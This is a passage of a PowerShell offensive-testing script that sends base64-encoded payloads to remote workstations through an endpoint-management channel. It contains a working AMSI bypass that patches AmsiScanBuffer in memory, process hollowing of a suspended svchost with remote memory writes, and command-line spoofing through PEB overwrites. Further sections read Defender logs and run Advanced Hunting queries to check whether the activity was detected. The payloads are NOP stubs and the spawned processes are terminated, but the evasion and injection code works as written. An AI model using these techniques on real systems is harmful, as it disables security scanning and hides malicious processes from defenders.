    $out += "  GRANDPARENT_PID=$grandParentPid NAME=$($grandProc.ProcessName)`n"

    $hGP = [ProcInj]::OpenProcess(0x001FFFFF, $false, $grandParentPid)
    $gpErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  GRANDPARENT_ALL=$( if($hGP -ne [IntPtr]::Zero){'OK'}else{"DENIED err=$gpErr"} )`n"
    if ($hGP -ne [IntPtr]::Zero) { [ProcInj]::CloseHandle($hGP) | Out-Null }

    # Try on a non-PPL process (svchost)
    $svchost = Get-Process svchost | Select-Object -First 1
    $hSvc = [ProcInj]::OpenProcess(0x001FFFFF, $false, $svchost.Id)
    $svcErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  SVCHOST_PID=$($svchost.Id) ALL_ACCESS=$( if($hSvc -ne [IntPtr]::Zero){'OK'}else{"DENIED err=$svcErr"} )`n"

    if ($hSvc -ne [IntPtr]::Zero) {
        $allocSvc = [ProcInj]::VirtualAllocEx($hSvc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
        $out += "  SVCHOST_ALLOC=$( if($allocSvc -ne [IntPtr]::Zero){"OK"}else{"DENIED"} )`n"
        if ($allocSvc -ne [IntPtr]::Zero) {
            $sc = [byte[]](0x90,0x90,0x90,0x90,0xC3)
            $wr = 0
            $wOK = [ProcInj]::WriteProcessMemory($hSvc, $allocSvc, $sc, [uint32]$sc.Length, [ref]$wr)
            $out += "  SVCHOST_WRITE=$wOK BYTES=$wr`n"
        }
        [ProcInj]::CloseHandle($hSvc) | Out-Null
    }
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$injectB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($parentInject))
Run-Test -testName "PARENT_INJECT_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $injectB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 6: Process Hollowing -- CreateProcess SUSPENDED + Unmap + Write
# ============================================================
Write-Output "`n=== PHASE 6: PROCESS HOLLOWING ==="

$processHollow = @'
$out = ""
$out += "[PROCESS_HOLLOW]`n"
try {
    # AMSI bypass
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class AB3 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
}
"@
    $h=[AB3]::LoadLibrary("amsi.dll"); $p=[AB3]::GetProcAddress($h,"AmsiScanBuffer")
    $o=0; [AB3]::VirtualProtect($p,[UIntPtr]::new(6),0x40,[ref]$o)|Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$p,6)
    $d=0; [AB3]::VirtualProtect($p,[UIntPtr]::new(6),$o,[ref]$d)|Out-Null
    $out += "  AMSI=BYPASSED`n"

    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class Hollow {
    [DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)]
    public static extern bool CreateProcess(string app, string cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, string dir, byte[] si, byte[] pi);
    [DllImport("ntdll.dll")] public static extern int NtUnmapViewOfSection(IntPtr proc, IntPtr baseAddr);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, uint sz, uint alloc, uint prot);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint wr);
    [DllImport("kernel32.dll")] public static extern uint ResumeThread(IntPtr h);
    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern uint GetLastError();
    public const uint CREATE_SUSPENDED = 0x00000004;
    public const uint CREATE_NO_WINDOW = 0x08000000;
}
"@

    # Create svchost.exe in suspended state
    $si = New-Object byte[] 104  # STARTUPINFOW (x64)
    [BitConverter]::GetBytes([int]104).CopyTo($si, 0) # cb = sizeof
    $pi = New-Object byte[] 24   # PROCESS_INFORMATION (x64)

    $target = "$env:SystemRoot\System32\svchost.exe"
    $created = [Hollow]::CreateProcess($target, "$target -k netsvcs", [IntPtr]::Zero, [IntPtr]::Zero, $false,
        [Hollow]::CREATE_SUSPENDED -bor [Hollow]::CREATE_NO_WINDOW, [IntPtr]::Zero, $null, $si, $pi)
    $createErr = [Hollow]::GetLastError()
    $out += "  CREATE_SUSPENDED=$created ERR=$createErr`n"

    if ($created) {
        # Extract handles from PROCESS_INFORMATION
        $hProcess = [BitConverter]::ToInt64($pi, 0)
        $hThread = [BitConverter]::ToInt64($pi, 8)
        $dwProcessId = [BitConverter]::ToInt32($pi, 16)
        $out += "  HOLLOW_PID=$dwProcessId`n"
        $out += "  HPROCESS=$hProcess HTHREAD=$hThread`n"

        # Allocate memory in hollow process
        $hProc = [IntPtr]::new($hProcess)
        $allocAddr = [Hollow]::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
        $out += "  ALLOC=$( if($allocAddr -ne [IntPtr]::Zero){"OK addr=$allocAddr"}else{"FAIL"} )`n"

        if ($allocAddr -ne [IntPtr]::Zero) {
            # Write test payload (NOPs + RET)
            $payload = [byte[]](0x90,0x90,0x90,0x90,0xC3)
            $wr = 0
            $writeOK = [Hollow]::WriteProcessMemory($hProc, $allocAddr, $payload, [uint32]$payload.Length, [ref]$wr)
            $out += "  WRITE=$writeOK BYTES=$wr`n"
        }

        # Terminate the suspended process (don't actually resume with malicious code)
        [Hollow]::TerminateProcess($hProc, 0) | Out-Null
        [Hollow]::CloseHandle($hProc) | Out-Null
        [Hollow]::CloseHandle([IntPtr]::new($hThread)) | Out-Null
        $out += "  TERMINATED=YES (safety)`n"
    }

    # Also test: can we create OTHER processes suspended?
    foreach ($bin in @('notepad.exe','cmd.exe','powershell.exe')) {
        $si2 = New-Object byte[] 104; [BitConverter]::GetBytes([int]104).CopyTo($si2,0)
        $pi2 = New-Object byte[] 24
        $path = "$env:SystemRoot\System32\$bin"
        $ok = [Hollow]::CreateProcess($path, $path, [IntPtr]::Zero, [IntPtr]::Zero, $false,
            [Hollow]::CREATE_SUSPENDED -bor [Hollow]::CREATE_NO_WINDOW, [IntPtr]::Zero, $null, $si2, $pi2)
        $pid2 = [BitConverter]::ToInt32($pi2, 16)
        $out += "  ${bin}_SUSPENDED=$ok PID=$pid2`n"
        if ($ok) {
            [Hollow]::TerminateProcess([IntPtr]::new([BitConverter]::ToInt64($pi2,0)), 0) | Out-Null
            [Hollow]::CloseHandle([IntPtr]::new([BitConverter]::ToInt64($pi2,0))) | Out-Null
            [Hollow]::CloseHandle([IntPtr]::new([BitConverter]::ToInt64($pi2,8))) | Out-Null
        }
    }
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$hollowB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($processHollow))
Run-Test -testName "HOLLOW_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $hollowB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 7: Argument Spoofing -- PEB Manipulation
# ============================================================
Write-Output "`n=== PHASE 7: ARGUMENT SPOOFING ==="

$argSpoof = @'
$out = ""
$out += "[ARG_SPOOF]`n"
try {
    # AMSI bypass
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class AB4 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
}
"@
    $h=[AB4]::LoadLibrary("amsi.dll"); $p=[AB4]::GetProcAddress($h,"AmsiScanBuffer")
    $o=0; [AB4]::VirtualProtect($p,[UIntPtr]::new(6),0x40,[ref]$o)|Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$p,6)
    $d=0; [AB4]::VirtualProtect($p,[UIntPtr]::new(6),$o,[ref]$d)|Out-Null
    $out += "  AMSI=BYPASSED`n"

    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class ArgSpoof {
    [DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)]
    public static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, string dir, byte[] si, byte[] pi);
    [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int cls, IntPtr info, uint len, out uint ret);
    [DllImport("ntdll.dll")] public static extern int NtReadVirtualMemory(IntPtr h, IntPtr ba, byte[] buf, uint len, out uint rd);
    [DllImport("ntdll.dll")] public static extern int NtWriteVirtualMemory(IntPtr h, IntPtr ba, byte[] buf, uint len, out uint wr);
    [DllImport("ntdll.dll")] public static extern int NtResumeThread(IntPtr h, out uint count);
    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    public const uint CREATE_SUSPENDED = 0x00000004;
    public const uint CREATE_NO_WINDOW = 0x08000000;
}
"@

    # Create cmd.exe suspended with REAL args (whoami)
    $realCmd = "cmd.exe /c whoami"
    $si = New-Object byte[] 104; [BitConverter]::GetBytes([int]104).CopyTo($si,0)
    $pi = New-Object byte[] 24

    $ok = [ArgSpoof]::CreateProcessW("$env:SystemRoot\System32\cmd.exe", $realCmd, [IntPtr]::Zero, [IntPtr]::Zero, $false,
        [ArgSpoof]::CREATE_SUSPENDED -bor [ArgSpoof]::CREATE_NO_WINDOW, [IntPtr]::Zero, $null, $si, $pi)
    $out += "  CREATE=$ok`n"

    if ($ok) {
        $hProc = [IntPtr]::new([BitConverter]::ToInt64($pi,0))
        $hThread = [IntPtr]::new([BitConverter]::ToInt64($pi,8))
        $pid = [BitConverter]::ToInt32($pi,16)
        $out += "  PID=$pid`n"

        # Query PEB address via NtQueryInformationProcess (ProcessBasicInformation = 0)
        $pbiSize = 48 # PROCESS_BASIC_INFORMATION x64
        $pbi = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($pbiSize)
        $retLen = 0
        $ntStatus = [ArgSpoof]::NtQueryInformationProcess($hProc, 0, $pbi, [uint32]$pbiSize, [ref]$retLen)
        $out += "  NTSTATUS=0x$($ntStatus.ToString('X8'))`n"

        if ($ntStatus -eq 0) {
            # PEB address is at offset 8 in PROCESS_BASIC_INFORMATION (x64)
            $pebAddr = [System.Runtime.InteropServices.Marshal]::ReadInt64($pbi, 8)
            $out += "  PEB=0x$($pebAddr.ToString('X16'))`n"

            # Read ProcessParameters pointer from PEB+0x20 (x64)
            $paramsBuf = New-Object byte[] 8; $rd = 0
            [ArgSpoof]::NtReadVirtualMemory($hProc, [IntPtr]::new($pebAddr + 0x20), $paramsBuf, 8, [ref]$rd) | Out-Null
            $paramsAddr = [BitConverter]::ToInt64($paramsBuf, 0)
            $out += "  PROCESS_PARAMS=0x$($paramsAddr.ToString('X16'))`n"

            # Read CommandLine UNICODE_STRING from ProcessParameters+0x70 (x64)
            # UNICODE_STRING: Length(2) + MaxLength(2) + pad(4) + Buffer(8)
            $uniStr = New-Object byte[] 16; $rd2 = 0
            [ArgSpoof]::NtReadVirtualMemory($hProc, [IntPtr]::new($paramsAddr + 0x70), $uniStr, 16, [ref]$rd2) | Out-Null
            $cmdLen = [BitConverter]::ToUInt16($uniStr, 0)
            $cmdMax = [BitConverter]::ToUInt16($uniStr, 2)
            $cmdBufAddr = [BitConverter]::ToInt64($uniStr, 8)
            $out += "  CMDLINE_LEN=$cmdLen MAX=$cmdMax BUF=0x$($cmdBufAddr.ToString('X16'))`n"

            # Read current command line
            $cmdBuf = New-Object byte[] $cmdLen; $rd3 = 0
            [ArgSpoof]::NtReadVirtualMemory($hProc, [IntPtr]::new($cmdBufAddr), $cmdBuf, [uint32]$cmdLen, [ref]$rd3) | Out-Null
            $originalCmd = [System.Text.Encoding]::Unicode.GetString($cmdBuf)
            $out += "  ORIGINAL_CMD=$originalCmd`n"

            # Now overwrite with fake args
            $fakeCmd = "cmd.exe /c echo I_AM_INNOCENT"
            $fakeBytes = [System.Text.Encoding]::Unicode.GetBytes($fakeCmd)
            $wr = 0
            $writeOK = [ArgSpoof]::NtWriteVirtualMemory($hProc, [IntPtr]::new($cmdBufAddr), $fakeBytes, [uint32]$fakeBytes.Length, [ref]$wr)
            $out += "  WRITE_FAKE=$( if($writeOK -eq 0){'OK'}else{"FAIL status=$writeOK"} ) BYTES=$wr`n"

            # Update Length field
            $newLen = [BitConverter]::GetBytes([uint16]$fakeBytes.Length)
            $wr2 = 0
            [ArgSpoof]::NtWriteVirtualMemory($hProc, [IntPtr]::new($paramsAddr + 0x70), $newLen, 2, [ref]$wr2) | Out-Null

            # Verify the fake args took
            $verifyBuf = New-Object byte[] ($fakeBytes.Length); $rd4 = 0
            [ArgSpoof]::NtReadVirtualMemory($hProc, [IntPtr]::new($cmdBufAddr), $verifyBuf, [uint32]$fakeBytes.Length, [ref]$rd4) | Out-Null
            $verifiedCmd = [System.Text.Encoding]::Unicode.GetString($verifyBuf)
            $out += "  VERIFIED_CMD=$verifiedCmd`n"
            $out += "  SPOOF_SUCCESS=$($verifiedCmd -eq $fakeCmd)`n"
        }

        [System.Runtime.InteropServices.Marshal]::FreeHGlobal($pbi)
        [ArgSpoof]::TerminateProcess($hProc, 0) | Out-Null
        [ArgSpoof]::CloseHandle($hProc) | Out-Null
        [ArgSpoof]::CloseHandle($hThread) | Out-Null
        $out += "  TERMINATED=YES`n"
    }
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$spoofB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($argSpoof))
Run-Test -testName "ARG_SPOOF_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $spoofB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 8: Defender Log Files Deep Dive (ws4 + ws2)
# ============================================================
Write-Output "`n=== PHASE 8: DEFENDER LOG FILES ==="

$defLogs = @'
$out = ""
$out += "[DEF_LOGS_DEEP]`n"
try {
    $defBase = "$env:ProgramData\Microsoft\Windows Defender"
    $out += "  DEF_BASE=$defBase`n"

    # Support directory
    $support = "$defBase\Support"
    if (Test-Path $support) {
        $files = Get-ChildItem $support -ErrorAction SilentlyContinue
        $out += "  SUPPORT_FILES=$($files.Count)`n"
        foreach ($f in $files | Select-Object -First 10) {
            $out += "    $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))`n"
        }

        # Read MPLog (last 50 lines -- contains scan results, detection info)
        $mplog = Get-ChildItem "$support\MPLog-*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1
        if ($mplog) {
            $out += "  MPLOG=$($mplog.Name) SIZE=$($mplog.Length)`n"
            $content = Get-Content $mplog.FullName -Tail 30 -ErrorAction SilentlyContinue
            foreach ($line in $content) {
                if ($line -match 'threat|detect|malware|block|quarantine|eicar|exclu|amsi|tamper|realtime|disable' -and $line.Length -gt 5) {
                    $out += "    MPLOG: $($line.Substring(0,[Math]::Min(120,$line.Length)))`n"
                }
            }
        }
    }

    # Scan directory
    $scans = "$defBase\Scans"
    if (Test-Path $scans) {
        $scanFiles = Get-ChildItem $scans -Recurse -ErrorAction SilentlyContinue | Measure-Object
        $out += "  SCAN_FILES=$($scanFiles.Count)`n"

        # Detection files
        $detections = Get-ChildItem "$scans\History\Service\DetectionHistory" -Recurse -ErrorAction SilentlyContinue
        $out += "  DETECTION_FILES=$($detections.Count)`n"
        foreach ($det in $detections | Select-Object -First 5) {
            $out += "    DET: $($det.FullName.Replace($scans,'')) SIZE=$($det.Length) MOD=$($det.LastWriteTime.ToString('HH:mm'))`n"
        }
    }

    # Quarantine
    $quarantine = "$defBase\Quarantine"
    if (Test-Path $quarantine) {
        $qFiles = Get-ChildItem $quarantine -Recurse -ErrorAction SilentlyContinue
        $out += "  QUARANTINE_FILES=$($qFiles.Count)`n"
        foreach ($q in $qFiles | Select-Object -First 5) {
            $out += "    Q: $($q.Name) SIZE=$($q.Length)`n"
        }
    }

    # EventStore.db (binary database of Defender events)
    $eventStore = "$defBase\Scans\History\Service\EventStore.db"
    if (Test-Path $eventStore) {
        $esSize = (Get-Item $eventStore).Length
        $out += "  EVENTSTORE_DB=$esSize bytes`n"
        # Read first 256 bytes to identify format
        $esBytes = [System.IO.File]::ReadAllBytes($eventStore)
        $esHeader = ($esBytes[0..31] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "  EVENTSTORE_HDR=$esHeader`n"
    }

    # WppTracing (ETW traces from Defender)
    $wpp = "$defBase\Support\WppTracing"
    if (Test-Path $wpp) {
        $wppFiles = Get-ChildItem $wpp -ErrorAction SilentlyContinue
        $out += "  WPP_FILES=$($wppFiles.Count)`n"
        foreach ($w in $wppFiles | Select-Object -First 3) {
            $out += "    WPP: $($w.Name) SIZE=$($w.Length)`n"
        }
    }

    # Defender event log -- deep dive with filtering
    $defEvents = Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 50 -ErrorAction SilentlyContinue
    $out += "  DEF_EVENTS_50=$($defEvents.Count)`n"
    $eventCounts = @{}
    foreach ($e in $defEvents) {
        $key = "ID_$($e.Id)"
        if (-not $eventCounts.ContainsKey($key)) { $eventCounts[$key] = 0 }
        $eventCounts[$key]++
    }
    foreach ($kv in $eventCounts.GetEnumerator()) { $out += "    $($kv.Key)=$($kv.Value)`n" }

    # Interesting events detail (malware, RT changes, config, exclusions)
    foreach ($e in $defEvents) {
        if ($e.Id -in @(1116,1117,1118,1119,5001,5000,5004,5007,5010,5012,1006,1007,1015)) {
            $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
            $out += "  EVT: ID=$($e.Id) T=$($e.TimeCreated.ToString('HH:mm:ss')) M=$($msg.Substring(0,[Math]::Min(100,$msg.Length)))`n"
        }
    }

    # Security event log -- 4688 (process creation)
    $secEvents = Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 20 -ErrorAction SilentlyContinue
    $out += "  SEC_4688=$($secEvents.Count)`n"
    foreach ($e in $secEvents | Select-Object -First 5) {
        $cmdLine = ($e.Properties | Where-Object { $_.Value -is [string] -and $_.Value.Length -gt 10 } | Select-Object -First 1).Value
        if ($cmdLine) {
            $out += "    4688: $($e.TimeCreated.ToString('HH:mm')) CMD=$($cmdLine.Substring(0,[Math]::Min(80,$cmdLine.Length)))`n"
        }
    }

    # SENSE event log
    $senseEvents = Get-WinEvent -LogName 'Microsoft-Windows-SENSE/Operational' -MaxEvents 10 -ErrorAction SilentlyContinue
    $out += "  SENSE_EVENTS=$($senseEvents.Count)`n"
    foreach ($e in $senseEvents | Select-Object -First 3) {
        $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
        $out += "    SENSE: ID=$($e.Id) T=$($e.TimeCreated.ToString('HH:mm:ss')) M=$($msg.Substring(0,[Math]::Min(80,$msg.Length)))`n"
    }
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$defLogsB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($defLogs))

# Run on ws4 (active Defender) and ws2 (disabled Defender) in sequence
Run-Test -testName "DEF_LOGS_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $defLogsB64 -timeoutSec 180
Start-Sleep -Seconds 8
Run-Test -testName "DEF_LOGS_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $defLogsB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 9: Advanced Hunting -- Full OPSEC Audit for iter12
# ============================================================
Write-Output "`n=== PHASE 9: ADVANCED HUNTING OPSEC ==="

$ahQueries = @(
    @{
        Name = "AH_ALERTS_NEW"
        Query = "DeviceAlertEvents | where Timestamp > ago(2h) | summarize AlertCount=count() by DeviceName, Title, Severity | order by AlertCount desc | limit 30"
    },
    @{
        Name = "AH_INJECT_EVENTS"
        Query = "DeviceEvents | where Timestamp > ago(2h) and ActionType in ('NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','CreateRemoteThreadApiCall','WriteToLsassProcessMemory','ReadLsassProcessMemory','NtMapViewOfSectionApiCall') | summarize Count=count() by DeviceName, ActionType | order by Count desc"
    },
    @{
        Name = "AH_HOLLOW_EVENTS"
        Query = "DeviceProcessEvents | where Timestamp > ago(2h) and (InitiatingProcessFileName =~ 'SenseIR.exe' or InitiatingProcessParentFileName =~ 'SenseIR.exe') | summarize Count=count() by DeviceName, FileName, ProcessCommandLine=substring(ProcessCommandLine,0,100) | order by Count desc | limit 20"
    },
    @{
        Name = "AH_AMSI_DETECT"
        Query = "DeviceEvents | where Timestamp > ago(2h) and ActionType has 'amsi' | summarize Count=count() by DeviceName, ActionType, AdditionalFields=substring(tostring(AdditionalFields),0,100) | limit 20"
    },
    @{
        Name = "AH_EXCL_CHANGES"
        Query = "DeviceRegistryEvents | where Timestamp > ago(2h) and RegistryKey has 'Exclusions' | summarize Count=count() by DeviceName, ActionType, RegistryKey | order by Count desc"
    },
    @{
        Name = "AH_FILE_DROPS"
        Query = "DeviceFileEvents | where Timestamp > ago(2h) and (FileName endswith '.com' or FileName endswith '.dll' or FileName endswith '.hiv' or FileName has 'eicar' or FileName has 'payload') | project Timestamp, DeviceName, FileName, FolderPath, ActionType, FileSize=FileSize | limit 20"
    },
    @{
        Name = "AH_RT_TOGGLE"
        Query = "DeviceRegistryEvents | where Timestamp > ago(2h) and RegistryKey has 'DisableRealtimeMonitoring' | project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName, RegistryValueData | limit 10"
    },
    @{
        Name = "AH_PROC_TREE"
        Query = "DeviceProcessEvents | where Timestamp > ago(2h) and InitiatingProcessFileName =~ 'powershell.exe' and InitiatingProcessParentFileName =~ 'SenseIR.exe' | project Timestamp, DeviceName, FileName, ProcessCommandLine=substring(ProcessCommandLine,0,80), ProcessId | order by Timestamp desc | limit 20"
    }
)

foreach ($q in $ahQueries) {
    Write-Output "  [$($q.Name)] Running AH query..."
    try {
        $ahBody = @{ Query = $q.Query } | ConvertTo-Json
        $ahResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $ahBody -ContentType 'application/json'
        $rowCount = if ($ahResp.Results) { $ahResp.Results.Count } else { 0 }
        $output = "Rows=$rowCount`n"
        foreach ($row in $ahResp.Results | Select-Object -First 10) {
            $output += "  $($row | ConvertTo-Json -Compress)`n"
        }
        $results[$q.Name] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "  [$($q.Name)] $rowCount rows"
    } catch {
        $errBody = $null
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        $results[$q.Name] = @{ Status = 'Failed'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "ERROR: $($_.Exception.Message) BODY=$errBody" }
        Write-Output "  [$($q.Name)] FAILED: $($_.Exception.Message)"
    }
    Start-Sleep -Seconds 3
}

# ============================================================
# Phase 10: Cross-Machine Verification -- ws3 + blackhat
# ============================================================
Write-Output "`n=== PHASE 10: CROSS-MACHINE VERIFY ==="

$crossPayload = @'
$out = ""
$out += "[CROSS_VERIFY]`n"
$out += "  HOST=$(hostname)`n"
$out += "  USER=$(whoami)`n"
$out += "  PID=$PID`n"
$out += "  OS=$([System.Environment]::OSVersion.VersionString)`n"

# Defender state
$def = Get-MpComputerStatus -ErrorAction SilentlyContinue
$out += "  RT=$($def.RealTimeProtectionEnabled) BM=$($def.BehaviorMonitorEnabled)`n"
$out += "  TAMPER=$($def.IsTamperProtected) AV=$($def.AntivirusEnabled)`n"

# LSASS PPL
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$out += "  LSASS_PID=$($lsass.Id)`n"

# Check iter11 canaries
$pso = "$env:TEMP\PSScriptOutputs"
if (Test-Path $pso) {
    $canaries = Get-ChildItem $pso -Filter "canary*" -ErrorAction SilentlyContinue
    $out += "  CANARIES=$($canaries.Count)`n"
    foreach ($c in $canaries) { $out += "    $($c.Name) SIZE=$($c.Length) MOD=$($c.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))`n" }
}

# Process count
$out += "  PROCS=$((Get-Process).Count)`n"

# Network
$ips = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notlike '127.*' }
foreach ($ip in $ips) { $out += "  IP=$($ip.IPAddress)/$($ip.PrefixLength)`n" }

$out
'@

$crossB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($crossPayload))
Run-Test -testName "CROSS_WS3" -machineId $ws3 -scriptName "st3_b64exec.ps1" -args_val $crossB64 -timeoutSec 120
Start-Sleep -Seconds 5
Run-Test -testName "CROSS_FS1" -machineId $fs1 -scriptName "st3_b64exec.ps1" -args_val $crossB64 -timeoutSec 120

# ============================================================
# SAVE RESULTS
# ============================================================
$elapsed = (Get-Date) - $startTime
Write-Output "`n=== ITER12 COMPLETE ==="
Write-Output "Duration: $($elapsed.ToString('hh\:mm\:ss'))"
Write-Output "Tests: $($results.Count)"

$passed = ($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$failed = ($results.Values | Where-Object { $_.Status -ne 'Succeeded' }).Count
Write-Output "PASSED: $passed  FAILED: $failed"

foreach ($kv in $results.GetEnumerator() | Sort-Object { $_.Value.Timestamp }) {
    Write-Output "  $($kv.Key): $($kv.Value.Status) at $($kv.Value.Timestamp)"
}

# Save to file
$resultsJson = $results | ConvertTo-Json -Depth 5
$resultsJson | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter12_results.txt" -Encoding Unicode -Force
Write-Output "Results saved to iter12_results.txt"
